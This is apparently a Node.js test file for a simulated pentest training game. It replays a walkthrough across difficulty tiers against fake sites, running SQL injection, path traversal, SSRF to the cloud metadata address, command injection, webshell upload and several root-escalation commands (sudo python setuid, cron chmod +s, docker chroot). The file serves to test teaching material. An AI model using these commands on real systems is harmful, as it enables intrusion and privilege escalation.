// Follows the walkthrough's commands literally on every Cyber Desktop tier and at depth 4:
// recon, discovery, login, staff, LFI, backup, SSRF, command injection, upload, shell, root.
// Every objective the range lists must tick, both flags must be readable, and no command may
// answer "command not found" or leave the learner without the next step.
const fs = require('fs'), path = require('path'), vm = require('vm');
const root = path.join(__dirname, '..');
const fail = [];
const check = (cond, msg) => { if (!cond) fail.push(msg); };
const store = new Map();
const A = { cur: 'cyber', toast() { }, cyberBank: null, api: async () => ({ books: [] }) };
const ctx = {
  A, console, Math, Date, JSON, Array, Object, String, Number, Boolean, RegExp, Error, Map, Set,
  URL, URLSearchParams, Promise, parseInt, parseFloat, isNaN, isFinite, encodeURIComponent, decodeURIComponent,
  btoa: s => Buffer.from(String(s), 'binary').toString('base64'),
  atob: s => Buffer.from(String(s), 'base64').toString('binary'),
  setTimeout: () => 1, clearTimeout() { }, setInterval: () => 1, clearInterval() { },
  localStorage: { getItem: k => store.has(k) ? store.get(k) : null, setItem: (k, v) => store.set(k, String(v)), removeItem: k => store.delete(k) },
  ls: { get: (k, d) => store.has(k) ? store.get(k) : d, set: (k, v) => store.set(k, String(v)) }
};
ctx.self = ctx.window = ctx.globalThis = ctx;
ctx.document = { addEventListener() { }, createElement: () => ({ style: {}, classList: { add() { }, remove() { } }, setAttribute() { }, appendChild() { } }) };
ctx.TerminalPlayground = { shells: [], splitTop: (text, seps) => String(text).split(seps[0]).map(part => part.trim()).filter(Boolean) };
vm.createContext(ctx);
for (const f of ['web/js/cyber-dark-leaks.js', 'web/js/cyber-user-pcs.js', 'web/js/cyber-dark-web.js', 'web/js/cyber-web-universe.js', 'web/js/cyber-flags.js', 'web/js/terminal-pentest.js']) {
  vm.runInContext(fs.readFileSync(path.join(root, f), 'utf8'), ctx, { filename: f });
}
const W = A.cyberWeb, TP = ctx.TerminalPlayground;
W.ensure();
const sites = W.all().filter(s => !s.portal && !s.hub && !s.dark && s.sec);

const ROOT_STEPS = {
  'sudo-python': ['sudo -l', 'sudo /usr/bin/python3 -c "import os; os.setuid(0); os.system(\'/bin/sh\')"'],
  'suid-find': ['sudo -l', 'find / -perm -4000 2>/dev/null', 'sudo apt-get update'],
  'writable-cron': ['crontab -l', 'ls -l /opt/backup.sh', 'echo "chmod +s /bin/bash" > /opt/backup.sh', 'wait'],
  'docker-group': ['id', 'docker run -v /:/mnt alpine chroot /mnt /bin/sh'],
  'ssh-key': ['cat /home/maint/.ssh/id_rsa > /tmp/maint.key', 'ssh -i /tmp/maint.key root@localhost']
};

function chain(p, site, depth) {
  const label = site.sec.difficulty + (depth > 1 ? ' depth ' + depth : '');
  const host = site.host, H = 'http://' + host, ip = site.ip;
  const snap = p.snapshot();
  check(snap.depth === depth, label + ': target is at depth ' + depth + ' (got ' + snap.depth + ')');
  const say = cmd => String(p.run(cmd) || '');

  check(/open  +22\/tcp|22\/tcp/.test(say('nmap -sV ' + ip)), label + ': nmap runs');
  check(/nginx/.test(say('whatweb ' + H)), label + ': whatweb answers');
  check(/Status: 403/.test(say('gobuster dir -u ' + H)), label + ': gobuster finds the 403 staff route');
  check(/User-agent/.test(say('curl -s ' + H + '/robots.txt')), label + ': robots.txt is readable');

  const hard = site.sec.sqliLogin === false;
  if (hard) {
    const leak = site.sec.credPath || site.sec.secretPath || (site.sec.leaks[0] || {}).path;
    check(say('curl -s ' + H + leak).includes(site.adminPass), label + ': the guide\'s leak command prints the password');
    check(/Signed in as <b>admin<\/b>/.test(say('curl -s "' + H + (site.sec.loginPath || '/login') + '?u=' + encodeURIComponent(site.adminLogin) + '&p=' + encodeURIComponent(site.adminPass) + '"')), label + ': the guide\'s sign-in command works');
  } else {
    check(/Signed in as <b>admin<\/b>/.test(say('curl "' + H + "/login?u=' OR 1=1-- &p=x\"")), label + ': the guide\'s SQL injection works');
  }
  const staff = say('curl -s ' + H + site.adminPath);
  check(staff.includes(site.flag), label + ': the staff page shows the web flag');
  check(snapshotDone(p, 'login') && snapshotDone(p, 'staff'), label + ': login and staff objectives ticked');

  if (depth > 1) {
    check(/root:x:0:0/.test(say('curl -s "' + H + '/download?file=../../../../etc/passwd"')), label + ': LFI reads /etc/passwd');
  }
  if (depth > 2) {
    say('curl -o backup.zip ' + H + '/backup.zip');
    check(/ADMIN_HASH/.test(say('unzip -p backup.zip app/.env')), label + ': backup holds the environment file');
    check(/instance|accessKeyId|role/i.test(say('curl -s "' + H + '/fetch?url=http://169.254.169.254/latest/meta-data/"')), label + ': SSRF reaches the metadata service');
  }
  if (depth > 3) {
    check(/uid=33/.test(say('curl -s "' + H + '/ping?host=127.0.0.1%3Bid"')), label + ': command injection runs id');
  }
  check(/stored/.test(say('curl -X POST "' + H + '/upload?file=shell.php"')), label + ': the upload stores a webshell');
  say('shell');
  check(/www-data/.test(say('id')), label + ': the shell is www-data');
  check(/www_/.test(say('cat /flag')), label + ': the web-user flag is readable');
  for (const cmd of ROOT_STEPS[snap.privesc] || []) say(cmd);
  check(/root/.test(say('id')), label + ': the guide\'s root commands land root');
  check(say('cat /root/flag.txt').includes(snap.flagRoot), label + ': the root flag is readable');
  say('exit');

  const after = p.snapshot();
  const undone = (after.objectives || []).filter(o => !o.done).map(o => o.id);
  check(undone.length === 0, label + ': every objective ticked (left: ' + undone.join(', ') + ')');
  check(after.done.includes('root'), label + ': root objective ticked');
  check(after.done.includes('shell'), label + ': shell objective ticked');
}

function snapshotDone(p, id) {
  return (p.snapshot().objectives || []).some(o => o.id === id && o.done);
}

for (const tier of ['extremely-easy', 'easy', 'medium', 'hard', 'extreme']) {
  const site = sites.find(s => s.sec.difficulty === tier);
  if (!site) { fail.push('no site for ' + tier); continue; }
  TP.setPentestLibraries([{ title: site.brand, name: site.host, host: site.host, ip: site.ip, cyberSite: site, html: '' }]);
  const p = TP.makePentest({ prompt: () => 'kali@pentest:~$ ' });
  p.run('target 1');
  for (let depth = 1; depth <= 4; depth++) {
    if (depth > 1) {
      const advanced = String(p.run('next') || '');
      check(/DEPTH 4|DEPTH 2|DEPTH 3/.test(advanced) && p.snapshot().depth === depth, tier + ': next moves to depth ' + depth + ' (' + advanced.slice(0, 40) + ')');
    }
    chain(p, site, depth);
  }
}
console.log('chains run', 20);
console.log('guide chain: ' + (fail.length ? 'FAILURES ' + fail.length : 'ALL OK'));
fail.slice(0, 40).forEach(f => console.log('  FAIL ' + f));
process.exitCode = fail.length ? 1 : 0;
